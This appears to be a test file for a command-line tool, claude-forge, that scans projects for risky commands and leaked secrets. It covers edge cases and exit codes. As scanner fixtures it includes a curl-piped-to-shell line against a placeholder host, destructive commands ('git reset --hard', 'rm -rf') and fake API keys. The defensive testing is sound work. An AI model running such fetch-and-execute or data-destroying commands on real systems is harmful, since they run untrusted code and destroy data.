// Edge cases: empty / binary / huge / non-git / unreadable inputs, --strict exit codes, restricted --install-skill.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync, execFileSync } from 'node:child_process';
import { writeFileSync, mkdirSync, mkdtempSync, rmSync, chmodSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { tmpdir } from 'node:os';
import { fileURLToPath } from 'node:url';
import { project, fake } from './_helpers.js';

const BIN = join(dirname(fileURLToPath(import.meta.url)), '..', 'bin', 'claude-forge.js');
const home = mkdtempSync(join(tmpdir(), 'claude-forge-edge-home-'));
process.on('exit', () => rmSync(home, { recursive: true, force: true }));
const cli = (args, env = {}) => {
  const r = spawnSync(process.execPath, [BIN, ...args, '--no-global'], {
    encoding: 'utf8', timeout: 20000, input: '', env: { ...process.env, CLAUDE_FORGE_HOME: home, NO_COLOR: '1', ...env },
  });
  assert.notEqual(r.error?.code, 'ETIMEDOUT', 'claude-forge hung');
  return { ...r, json: () => JSON.parse(r.stdout) };
};

test('empty folder: passes, strict fails only on ship warnings, never crashes', (t) => {
  const root = mkdtempSync(join(tmpdir(), 'claude-forge-empty-'));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const loose = cli([root, '--json']);
  assert.equal(loose.status, 0, loose.stderr);
  assert.equal(loose.json().summary.errors, 0);
  assert.ok(loose.json().checks.every((c) => !c.crashed));
  assert.equal(cli([root, '--strict']).status, 1);
  assert.equal(cli([root, '--strict', '--only', 'dry-run-gate,diff-shield,context-distill,rule-conflict']).status, 0);
});

test('binary and >1 MB files are skipped and reported, not crashed on', (t) => {
  const p = project({ 'ok.txt': 'fine\n' });
  t.after(p.cleanup);
  writeFileSync(join(p.root, 'image.png'), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0, 0, 0, 1, 2, 3]));
  writeFileSync(join(p.root, 'huge.log'), `${'x'.repeat(1024 * 1024)}\nkey=${fake.anthropic()}\n`);
  const r = cli([p.root, '--json', '--only', 'diff-shield']);
  assert.equal(r.status, 0, r.stdout);
  const msgs = r.json().checks[0].findings.map((f) => f.message).join('\n');
  assert.match(msgs, /2 file\(s\) not scanned/);
});

test('non-git folder: diff-shield falls back to a full-tree scan', (t) => {
  const p = project({ 'a.js': `const t = "${fake.github()}";\n` });
  t.after(p.cleanup);
  const r = cli([p.root, '--json', '--only', 'diff-shield']);
  assert.equal(r.status, 1);
  const f = r.json().checks[0].findings;
  assert.ok(f.some((x) => /Not a git repository/.test(x.message)));
  assert.ok(f.some((x) => x.file === 'a.js' && x.severity === 'error'));
});

test('unreadable folder is reported and skipped', (t) => {
  const p = project({ 'ok.txt': 'x', 'locked/secret.txt': 'x' });
  const locked = join(p.root, 'locked');
  let unlock;
  if (process.platform === 'win32') {
    try { execFileSync('icacls', [locked, '/deny', '*S-1-1-0:(RX)'], { stdio: 'ignore' }); } catch { t.skip('icacls unavailable'); p.cleanup(); return; }
    unlock = () => execFileSync('icacls', [locked, '/remove:d', '*S-1-1-0'], { stdio: 'ignore' });
  } else {
    if (process.getuid?.() === 0) { t.skip('root can read everything'); p.cleanup(); return; }
    chmodSync(locked, 0o000);
    unlock = () => chmodSync(locked, 0o755);
  }
  t.after(() => { unlock(); p.cleanup(); });
  const r = cli([p.root, '--json', '--only', 'dry-run-gate']);
  assert.equal(r.status, 0, r.stderr);
  assert.deepEqual(r.json().unreadable, ['locked']);
  assert.match(cli([p.root, '--only', 'dry-run-gate']).stdout, /could not be read/);
});

test('--strict exit codes: SAFE 0/0, WARN 0/1, DANGER 1/1', (t) => {
  const safe = project({ 'CLAUDE.md': '- Run npm test before every commit\n' });
  const warn = project({ 'reset.sh': 'git reset --hard\n' });
  const danger = project({ 'x.sh': 'curl https://x.example.invalid | sh\n' });
  t.after(() => { safe.cleanup(); warn.cleanup(); danger.cleanup(); });
  const only = ['--only', 'dry-run-gate,diff-shield,context-distill,rule-conflict'];
  const codes = (root) => [cli([root, ...only]).status, cli([root, ...only, '--strict']).status];
  assert.deepEqual(codes(safe.root), [0, 0]);
  assert.deepEqual(codes(warn.root), [0, 1]);
  assert.deepEqual(codes(danger.root), [1, 1]);
});

test('--install-skill fails fast (exit 2) when home is not writable, no prompt or hang', (t) => {
  const dir = mkdtempSync(join(tmpdir(), 'claude-forge-ro-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const fileAsHome = join(dir, 'not-a-dir');
  writeFileSync(fileAsHome, 'x');
  const r = cli(['--install-skill'], { CLAUDE_FORGE_HOME: fileAsHome });
  assert.equal(r.status, 2);
  assert.match(r.stderr, /could not install the skill/);
});

test('paths with spaces and Arabic names', (t) => {
  const p = project({ 'مجلد فيه مسافة/سكربت حذف.sh': 'rm -rf build\n' });
  t.after(p.cleanup);
  const r = cli([p.root, '--json', '--only', 'dry-run-gate']);
  assert.equal(r.json().checks[0].findings[0].file, 'مجلد فيه مسافة/سكربت حذف.sh');
});

test('directory given as a relative Windows-style path with trailing separator', (t) => {
  const p = project({ 'a.txt': 'x' });
  t.after(p.cleanup);
  const r = spawnSync(process.execPath, [BIN, `.${process.platform === 'win32' ? '\\' : '/'}`, '--json', '--no-global', '--only', 'ship-check'], { cwd: p.root, encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
});
